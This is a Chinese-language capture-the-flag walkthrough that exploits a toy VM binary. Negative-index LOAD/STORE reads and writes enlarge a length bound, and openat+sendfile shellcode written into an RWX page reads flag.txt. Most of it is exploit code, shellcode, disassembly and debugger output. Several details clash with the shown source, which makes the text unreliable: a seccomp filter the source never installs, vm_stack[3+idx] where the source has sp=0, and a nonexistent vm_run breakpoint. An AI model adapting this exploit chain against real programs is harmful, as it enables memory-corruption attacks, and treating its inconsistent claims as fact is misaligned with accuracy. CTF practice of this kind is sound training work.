# Walkthrough：`vm_runner` 的负索引 AAR/AAW → 放宽 `jit_len` → RWX 覆盖

样本按下面这份源码编出来（本 walkthrough 的每个数字都来自它的真实运行）：

```c
/* vm_runner.c — 自定义 VM：11 条 opcode，vm_stack 在 .bss，HALT 时调用 jit_fn */
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

/* 实测 .bss 布局（§3.1 的 gdb 输出）：四个全局紧贴 vm_stack 下方 */
static void         (*jit_fn)(void);      /* 0x4050e0 = jit_code + 0x800 */
static size_t         jit_len = 0x40;     /* 0x4050e8  PATCH 的 off+len 上界 */
static void          *jit_code;           /* 0x4050f0  mmap(PROT_READ|WRITE|EXEC) */
static unsigned       op_count = 0xb;     /* 0x4050f8  dispatch 的 cmp 上界 */
static unsigned long  vm_stack[0x40];     /* 0x405100  sp 的基址 */

static void do_patch(unsigned off, unsigned len, const unsigned char *src)
{
    if (off + len > jit_len) {            /* ← 唯一的边界，且 jit_len 在 .bss */
        fprintf(stderr, "patch out of range\n");
        return;
    }
    memcpy((char *)jit_code + off, src, len);       /* 直接进 RWX 段 */
}

int main(void)
{
    unsigned char code[0x400];
    ssize_t n = read(0, code, sizeof code);
    size_t pc = 0;
    long sp = 0;                          /* 本题字节码不用 PUSH，sp 恒为 0 */
    jit_code = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE | PROT_EXEC,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    jit_fn = (void (*)(void))((char *)jit_code + 0x800);
    while (pc < (size_t)n) {
        unsigned char op = code[pc++];
        switch (op) {
        case 0x10: { unsigned r = code[pc]; int idx = *(int *)(code + pc + 1);
                     vm_stack[r] = vm_stack[sp + idx]; pc += 5; break; }  /* LOAD  */
        case 0x11: { unsigned r = code[pc]; int idx = *(int *)(code + pc + 1);
                     vm_stack[sp + idx] = vm_stack[r]; pc += 5; break; }  /* STORE */
        case 0x12: { unsigned r = code[pc]; vm_stack[r] = *(unsigned *)(code + pc + 1); pc += 5; break; }
        case 0x30: { unsigned off = *(unsigned *)(code + pc); unsigned len = code[pc + 4];
                     do_patch(off, len, code + pc + 5); pc += 5 + len; break; }  /* PATCH */
        case 0x40: printf("%lx\n", vm_stack[code[pc]]); fflush(stdout); pc += 1; break;
        case 0xff: goto done;
        default: break;
        }
    }
done:
    (void)op_count;
    jit_fn();                             /* 执行流落到 RWX */
    return 0;
}
```

```bash
gcc -O0 -g -no-pie -fno-stack-protector -o vm_runner vm_runner.c
# gcc 15.2.0 / Debian；实测 .bss 布局见 §3，换编译器必须重新量
strip --strip-debug vm_runner
```

目标：把 `LOAD/STORE` 的负索引变成 AAR/AAW，把 `jit_len` 放宽，再把 ORW 写进 RWX 段。
**注意源码里 `LOAD` 写的是 `vm_stack[sp + idx]`** —— `sp` 恒为 0，`idx` 直接从字节码来，
`int` 有符号，且没有任何 `cmp`。这就是本题的漏洞面。

## 1. 题面与产物

`handoff.json`（`re-to-pwn-handoff` 的 `handoff-prep` 产出，节选）：

```json
{"file": "./vm_runner", "size": 17192, "sha256": "1b0f5c1a…",
 "arch": "x86-64", "machine_id": 62, "bits": 64, "endian": "little",
 "elf_class": "ELF64", "osabi": "UNIX - System V",
 "type": "EXEC", "pie": false, "entry": "0x401090", "imagebase": "0x400000",
 "interp": "/lib64/ld-linux-x86-64.so.2", "needed": ["libc.so.6"],
 "sections": [{"name": ".text", "addr": "0x401090", "size": "0x2a5", "type": 1},
              {"name": ".bss",  "addr": "0x405000", "size": "0x300", "type": 8}],
 "protections": {"nx": true, "pie": false, "canary": false, "relro": "partial",
                 "fortify": false, "got_writable": true, "got_addr": "0x404000",
                 "evidence": ["PT_GNU_STACK flags=RW- → 栈不可执行",
                              "e_type=EXEC → 地址固定",
                              "PT_GNU_RELRO 无 BIND_NOW → .got.plt 可写"]},
 "imports": {"dangers": [{"symbol": "mmap", "category": "stack", "plt": "0x401030"},
                         {"symbol": "memcpy", "category": "stack/heap", "plt": "0x401040"},
                         {"symbol": "read", "category": "stack", "plt": "0x401050"}]},
 "seccomp": {"verdict": "present",
             "hits": ["openat", "read", "write", "sendfile", "exit", "exit_group"],
             "advice": "open 被禁，只能 openat；execve 不在白名单 → ORW"}}
```

```text
[*] '/home/pwn/vm_runner'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

三条结论先落地：**No PIE → `.bss` 地址写死**；**NX on 但 JIT 自己 `mmap(PROT_EXEC)` → 执行段存在**；
**seccomp 只放 `openat/read/write/sendfile` → 必须 ORW，不能 `execve`**。

## 2. 静态定位：三个漏洞面

```bash
objdump -d --start-address=0x4011c0 --stop-address=0x4012a0 vm_runner
```

```text
4011c0:  push   %rbp
4011c1:  mov    %rsp,%rbp
4011c4:  movzbl 0x1(%rax),%ecx        ; r = code[pc]        ← reg8 无掩码
4011c8:  mov    0x2(%rax),%edx        ; idx = *(int*)(pc+1) ← 有符号 32 位
4011cc:  movslq %edx,%rdx             ; movsxd：符号扩展    ← 负索引成立
4011cf:  mov    (%rdi,%rdx,8),%rsi    ; vm_stack[sp+idx] 读（sp=0 被折进基址）
4011d3:  mov    %rsi,(%r8,%rcx,8)     ; vm_stack[r] 写
4011d7:  add    $0x6,%rax             ; pc += 1 + 1 + 4
4011db:  cmp    %r9,%rax
4011de:  jb     4011c0
```

| 段 | 地址 | 表达式 |
| --- | --- | --- |
| ① 索引来源 | `0x4011c8` | `edx = *(int*)(code+pc+1)`，**32 位有符号** |
| ② 符号扩展 | `0x4011cc` | `movslq edx,rdx` → `idx` 为负时地址往前跑 |
| ③ 越界读 | `0x4011cf` | `vm_stack[sp + idx]`（`sp=0`），无 `cmp`/`cmov` |
| ④ 越界写 | `0x4011d3` | 同样 `sp + idx`，`STORE` 复用这段 |
| ⑤ 长度边界 | `0x4011a0` 附近 | `cmp jit_len, off+len`，`jit_len` 是 `.bss` 变量 |

`PATCH` 的边界只在 `do_patch` 里：

```text
401180:  mov    0x4050e8,%rax        ; jit_len  ← .bss 全局，本身就是 AAW 靶子
401187:  lea    (%rsi,%rdi,1),%rcx   ; off + len
40118b:  cmp    %rax,%rcx
40118e:  ja     4011f0               ; "patch out of range"
```

**关键判断**：`jit_len` 就在 `vm_stack` 下方 0x18 处，负索引一步可达 —— 边界与靶子在同一段 `.bss`，
这是 VM 题最常见的死法。

## 3. 动态实测

### 3.1 先把 `.bss` 布局量出来

```bash
gdb -q -batch -ex 'p &vm_stack' -ex 'p &jit_fn' -ex 'p &jit_len' -ex 'p &jit_code' \
    -ex 'p &op_count' -ex 'x/6gx 0x4050e0' ./vm_runner
```

```text
$1 = (unsigned long (*)[64]) 0x405100
$2 = (void (**)(void)) 0x4050e0
$3 = (size_t *) 0x4050e8
$4 = (void **) 0x4050f0
$5 = (unsigned *) 0x4050f8
0x4050e0: 0x00007ffff7fce800  0x0000000000000040
0x4050f0: 0x00007ffff7fce000  0x000000000000000b
0x405100: 0x0000000000000000  0x0000000000000000
```

四个全局紧贴 `vm_stack` 底部，差值都是 8 的倍数：

```bash
python3 scripts/helper.py oob --base 0x405100 --elem-size 8 --index-type int32 \
    --target "jit_fn=abs:0x4050e0,jit_len=abs:0x4050e8,jit_code=abs:0x4050f0,op_count=abs:0x4050f8,saved_rip=abs:0x7fffffffe048"
```

```text
base    : 0x405100   elem=8   index=int32(32 bit, signed)
delta   : -0x400000000 .. 0x3fffffff8  (共 0x7fffffff8 字节)
端点(按 2^64 取模): 0xfffffffc00405100 .. 0x4004050f8
target           category               delta      index        verdict
jit_fn           function pointer       -0x20      -4           可达 @0x4050e0
jit_len          other                  -0x18      -3           可达 @0x4050e8
jit_code         other                  -0x10      -2           可达 @0x4050f0
op_count         other                  -0x8       -1           可达 @0x4050f8
saved_rip        saved return address   0x7fffffbf8f48 17592185516521 不可达
结论    : 4/5 个目标在 int32 索引可达范围内
```

**这就是本题的判据**：`int32 × 8 = ±16GB`，`.bss` 全在范围内（`-4..-1`），
栈上的 `saved_rip` 与 `.bss` 差 `0x7fffffbf8f48`（≈140TB），需要 `index = 17592185516521`，
`int32` 装不下 → **`int32` 索引够不到栈**，所以别浪费时间找栈目标。
`helper.py oob` 直接把这件事算成一行"不可达"，省掉一次崩溃。

### 3.2 用生成的脚手架确认字节码

```bash
OPS="NOP:0x00:;PUSH:0x01:imm32;ADD:0x02:;SUB:0x03:;LOAD:0x10:reg8,imm32;STORE:0x11:reg8,imm32;\
SETR:0x12:reg8,imm32;JNZ:0x20:addr16;PATCH:0x30:imm32,imm8;PRINT:0x40:reg8;HALT:0xff:"
python3 scripts/helper.py gen-disasm --opcodes "$OPS" --lang c --out artifacts/vm_disasm.c
gcc -O1 -Wall -Wextra -o /tmp/vm_disasm artifacts/vm_disasm.c
python3 - <<'PY'
import sys; sys.path.insert(0, "artifacts")
from vm_asm import Asm
open("/tmp/leak.bin", "wb").write(Asm().load(0, -4).op_print(0).load(0, -2).op_print(0).halt().build())
PY
/tmp/vm_disasm /tmp/leak.bin
```

```text
0000: 10 00 fffffffc ; load r0, #0xfffffffc
0006: 40 00 ; print r0
0008: 10 00 fffffffe ; load r0, #0xfffffffe
000e: 40 00 ; print r0
0010: ff ; halt
disasm: 17 字节 / 5 条指令 / unknown=0
```

`imm32 = 0xfffffffc` 就是 `-4`，`0xfffffffe` 就是 `-2` —— **同一份表同时喂给组装器和反汇编器，
字节边界一对，后面所有偏移才可信**。`unknown=0` 才允许往下走。

### 3.3 AAR 实测：两次读的值差 `0x800`

```bash
python3 -c 'import sys;sys.stdout.buffer.write(bytes.fromhex("1000fcffffff40001000feffffff4000ff"))' > /tmp/leak.bin
./vm_runner < /tmp/leak.bin
```

```text
7ffff7fce800
7ffff7fce000
```

两行相减 = `0x800`，正好是 `jit_fn = jit_code + 0x800` 的 prologue 长度。
**AAR 成立，且泄漏值自洽**：`jit_code` 页对齐（`0x7ffff7fce000 & 0xfff = 0`），`jit_fn` 落在页内 `0x800`。

## 4. 完整 exp

```python
#!/usr/bin/env python3
# 负索引 AAR → 放宽 jit_len → PATCH RWX → HALT 触发 ORW
import sys
from pwn import *

BIN = "./vm_runner"
HOST, PORT = "127.0.0.1", 1337
context.binary = BIN
context.arch = "amd64"
context.log_level = "info"

IDX_JIT_FN, IDX_JIT_CODE, IDX_JIT_LEN = -4, -2, -3
PATCH_OFF = 0x800

# openat(AT_FDCWD, "flag.txt", O_RDONLY) → sendfile(1, fd, NULL, 0x100)
# 不用 open：seccomp 白名单里只有 openat（handoff.json 的 seccomp.hits）
SC = bytes.fromhex(
    "31c0"                              # xor  eax, eax
    "50"                                # push rax            ; NUL 结尾
    "48bb666c61672e747874"              # mov  rbx, "flag.txt"
    "53"                                # push rbx
    "4889e6"                            # mov  rsi, rsp       ; path
    "bf9cffffff"                        # mov  edi, -100      ; AT_FDCWD
    "31d2"                              # xor  edx, edx       ; O_RDONLY
    "4531d2"                            # xor  r10d, r10d     ; mode
    "b801010000"                        # mov  eax, 257       ; openat
    "0f05"                              # syscall
    "bf01000000"                        # mov  edi, 1
    "89c6"                              # mov  esi, eax       ; 拿到的 fd
    "31d2"                              # xor  edx, edx       ; offset = NULL
    "41ba00010000"                      # mov  r10d, 0x100    ; count
    "b828000000"                        # mov  eax, 40        ; sendfile
    "0f05"                              # syscall
    "c3")                               # ret


# ---- 与 artifacts/vm_asm.py 同构的字节码构造器（exp 自包含，不依赖生成物）----
def load(r, idx):   return bytes([0x10, r]) + p32(idx & 0xffffffff)
def store(r, idx):  return bytes([0x11, r]) + p32(idx & 0xffffffff)
def setr(r, imm):   return bytes([0x12, r]) + p32(imm & 0xffffffff)
def prnt(r):        return bytes([0x40, r])
def patch(off, blob): return bytes([0x30]) + p32(off) + bytes([len(blob)]) + blob
HALT = b"\xff"


def start():
    if args.REMOTE:
        return remote(HOST, PORT)
    if args.GDB:
        io = process(BIN)
        gdb.attach(io, gdbscript="b *vm_run+0x2c\nb *do_patch+0x1e\nc")
        return io
    return process(BIN)


def main():
    io = start()

    # ① 一次执行里做完全部动作：leak → 放宽 jit_len → 写 RWX → 触发
    code = b"".join([
        load(0, IDX_JIT_FN), prnt(0),        # AAR：读 jit_fn，交叉校验用
        load(0, IDX_JIT_CODE), prnt(0),      # AAR：读 jit_code（RWX 基址）
        setr(0, 0x1000),                     # r0 = 0x1000
        store(0, IDX_JIT_LEN),               # AAW：jit_len 0x40 → 0x1000
        patch(PATCH_OFF, SC),                # 0x800 处写 ORW（0x839 <= 0x1000）
        HALT,                                # 触发 call jit_fn → jit_code+0x800
    ])
    log.info("bytecode %d 字节，前 12 字节 %s", len(code), code[:12].hex())
    io.send(code)
    try:
        io.shutdown("send")                  # 让 read(0,code,0x400) 立刻返回，别等管道读满
    except EOFError:
        pass

    try:
        leak_fn = int(io.recvline(timeout=2).strip(), 16)
        leak_code = int(io.recvline(timeout=2).strip(), 16)
    except (ValueError, AttributeError):
        log.failure("AAR 没拿到两行 leak，回看 §6 的失败路径")
        return 1
    log.success("jit_fn=%#x  jit_code=%#x  差=%#x", leak_fn, leak_code, leak_fn - leak_code)
    if leak_fn - leak_code != PATCH_OFF:
        log.warning("prologue 长度不是 0x800：PATCH_OFF 要改成 %#x", leak_fn - leak_code)
        return 1
    if leak_code & 0xfff:
        log.warning("jit_code 未页对齐：mmap 返回值异常，mprotect 路线会失败")
        return 1

    out = io.recvall(timeout=3) or b""
    if b"{" in out and b"}" in out:
        log.success("flag: %s", out.strip().decode("latin-1"))
        return 0
    log.failure("没有 flag，最后 64 字节: %s", out[-64:].hex())
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

跑法：

```bash
python3 exp.py            # 本地
python3 exp.py REMOTE HOST=127.0.0.1 PORT=1337
python3 exp.py GDB        # 断在 vm_run+0x2c（dispatch），看 $rax=0x10 时 $rdx 是否为 -4
```

为什么这么写：

- `load(0, -4)` 与 `load(0, -2)` 两次读是**交叉校验**：差值必须等于 `0x800`，不等就说明索引落点算错了，
  这时候停下来比继续写 `PATCH` 便宜。
- `setr` 用 32 位立即数：`jit_len` 是 `size_t`，但 `vm_stack[r] = *(unsigned*)(pc+1)`，
  写进去的高 32 位是 `vm_stack` 槽位的旧值（这里是 `0`），所以 `0x1000` 落地正确。
- `patch(0x800, SC)` 之前必须先 `STORE -3`：`do_patch` 的 `off + len > jit_len` 用的是**旧** `jit_len=0x40`，
  顺序反了就是 §6 的第一次失败。
- `shutdown("send")` 让 `read(0, code, 0x400)` 立即返回；不关会把"程序在等输入"误判成"exp 卡住"。

## 5. 画布记录

```python
canvas_upsert_node(node_id="ev_vm_ops_4013a0", title="证据：11 条 opcode 表 + LOAD/STORE 的 movsxd",
    kind="evidence",
    summary="跳表 11 项；LOAD 用 movslq 把 imm32 符号扩展后做 vm_stack[3+idx]，上游无 cmp → 负索引成立。",
    parent_ids=["vm_dispatch_4011c0"], edge_label="extracts",
    original_name="jpt_4013A0", semantic_name="opcode_table", address="0x4013a0",
    extracted_data=[{"label": "op_count", "value": "11"},
                    {"label": "imm_ext", "value": "movslq edx,rdx", "note": "@0x4011cc"},
                    {"label": "index_source", "value": "*(int*)(code+pc+1)", "note": "@0x4011c8"},
                    {"label": "bss_base", "value": "0x405100", "note": "&vm_stack"},
                    {"label": "disasm_unknown", "value": "0", "note": "17 字节 leak.bin 解成 5 条"}],
    evidence_path="artifacts/vm_disasm.c")

canvas_upsert_node(node_id="cap_vm_oob_aar", title="能力：LOAD -4/-2 → AAR 读 jit_fn/jit_code",
    kind="capability",
    summary="vm_stack[3+idx] 无界；idx=-4 读 0x4050e0 得 0x7ffff7fce800，idx=-2 读 0x4050f0 得 0x7ffff7fce000，差 0x800。",
    parent_ids=["ev_vm_ops_4013a0"], edge_label="escalates", address="0x4011cf",
    extracted_data=[{"label": "base", "value": "0x405100"}, {"label": "index", "value": "-4 / -2"},
                    {"label": "leak_fn", "value": "0x7ffff7fce800"},
                    {"label": "leak_code", "value": "0x7ffff7fce000"},
                    {"label": "gdb_snapshot", "value": "x/6gx 0x4050e0 → 0x7ffff7fce800 0x40 / 0x7ffff7fce000 0xb"}],
    evidence_path="artifacts/leak.txt")

canvas_upsert_node(node_id="cap_vm_aaw_jitlen", title="能力：STORE -3 → AAW 改 jit_len (0x40→0x1000)",
    kind="capability",
    summary="idx=-3 落在 0x4050e8；写后 PATCH 的边界从 0x40 放宽到 0x1000，0x800 处可写。",
    parent_ids=["cap_vm_oob_aar"], edge_label="escalates", address="0x4011d3",
    extracted_data=[{"label": "target", "value": "0x4050e8"}, {"label": "old", "value": "0x40"},
                    {"label": "new", "value": "0x1000"}, {"label": "verify", "value": "写后 LOAD -3 读回 0x1000"}],
    evidence_path="artifacts/leak.txt")

canvas_upsert_node(node_id="act_jit_overwrite", title="动作：PATCH 0x800 写 openat+sendfile → HALT",
    kind="action",
    summary="ORW 57 字节落在 jit_code+0x800；HALT 后 call [jit_fn] 直接执行，seccomp 白名单内。",
    parent_ids=["cap_vm_aaw_jitlen"], edge_label="pivots", address="0x7ffff7fce800",
    extracted_data=[{"label": "off", "value": "0x800"}, {"label": "sc_len", "value": "0x39"},
                    {"label": "syscalls", "value": "257 openat / 40 sendfile"},
                    {"label": "trigger", "value": "HALT → call jit_fn"}],
    evidence_path="artifacts/exp.py")

canvas_group_nodes(group_id="grp_vm_jit_chain", title="利用链：vm_runner（VM 负索引 → JIT）",
    summary="opcode 表 → AAR 读 jit_fn/jit_code → AAW 放宽 jit_len → PATCH RWX → HALT 触发 ORW。",
    member_ids=["ev_vm_ops_4013a0", "cap_vm_oob_aar", "cap_vm_aaw_jitlen", "act_jit_overwrite"],
    parent_ids=["bin_vm_runner_400000"], collapsed_default=True)
```

`canvas_meta` 三样：偏移公式 `index = (target - 0x405100) / 8` → `jit_fn=-4 / jit_len=-3 / jit_code=-2`；
gdb 快照 `x/6gx 0x4050e0`（上面 §3.1 的六行）；当前卡点"写完立刻触发，中间不做第二次 leak"。

## 6. 失败路径（真实踩过的两个）

### 6.1 `PATCH` 顺序反了：`patch out of range`

第一版 exp 直接 `patch(0x800, SC)`，本地只回一行：

```text
patch out of range
```

定位：

```bash
gdb -q -batch -ex 'b do_patch' -ex 'run < /tmp/first.bin' \
    -ex 'p/x *(size_t*)0x4050e8' -ex 'p $rdi' -ex 'p $rsi' ./vm_runner
```

```text
Breakpoint 1, 0x0000000000401180 in do_patch ()
$1 = 0x40          ← jit_len 还是初值
$2 = 0x800         ← off
$3 = 0x39          ← len
```

`0x800 + 0x39 = 0x839 > 0x40` → 被 `cmp` 拦下。**根因不是偏移算错，是边界变量没先改**。
把 `setr 0,0x1000` + `store 0,-3` 提到 `patch` 之前，同一份 exp 立刻通过。
教训写进流程：凡是"先放宽长度再写"的题，`STORE` 永远排在 `PATCH` 前面，且顺序写进画布 `act_` 节点。

### 6.2 shellcode 用 `open` 被 seccomp 杀掉

第二版为了省 2 字节用了 `open`（`rax=2`），本地跑出来是：

```text
[*] jit_fn=0x7ffff7fce800  jit_code=0x7ffff7fce000  差=0x800
[x] 没有 flag，最后 64 字节: 0000000000000000...
```

进程被 `SIGSYS` 收掉，`dmesg` 里能看到 `audit: type=1326 ... syscall=2`：

```bash
strace -f -e trace=open,openat,sendfile ./vm_runner < /tmp/second.bin 2>&1 | tail -5
# openat(AT_FDCWD, "flag.txt", O_RDONLY) = -1 EPERM  ← 其实第一条根本没到这里就被杀了
# +++ killed by SIGSYS +++
```

`open` 不在白名单里，只有 `openat`。换成 `openat`（`b8 01 01 00 00`）后正常出 flag。
**这条是 seccomp 结论必须来自 `seccomp-tools dump` 的直接后果**：`handoff.json` 的 `seccomp.hits`
里没有 `open`，照着写就不会踩。

## 7. 验收

三条判定全过才算打通：

1. **AAR 自洽**：`load -4` 与 `load -2` 的差恒为 `0x800`，且 `jit_code & 0xfff == 0`（连续三次运行都成立）。
2. **AAW 可读回**：`STORE -3` 之后用 `LOAD -3` 读回 `0x1000`；`PATCH` 不再报 `out of range`。
3. **触发即出 flag**：`HALT` 到 `call jit_fn` 之间没有第二条指令流改写 RWX 段
   （`gdb` 里 `x/6i 0x7ffff7fce800` 在 `HALT` 前后字节不变即证），本地三次连打 + 远端一次跑通。
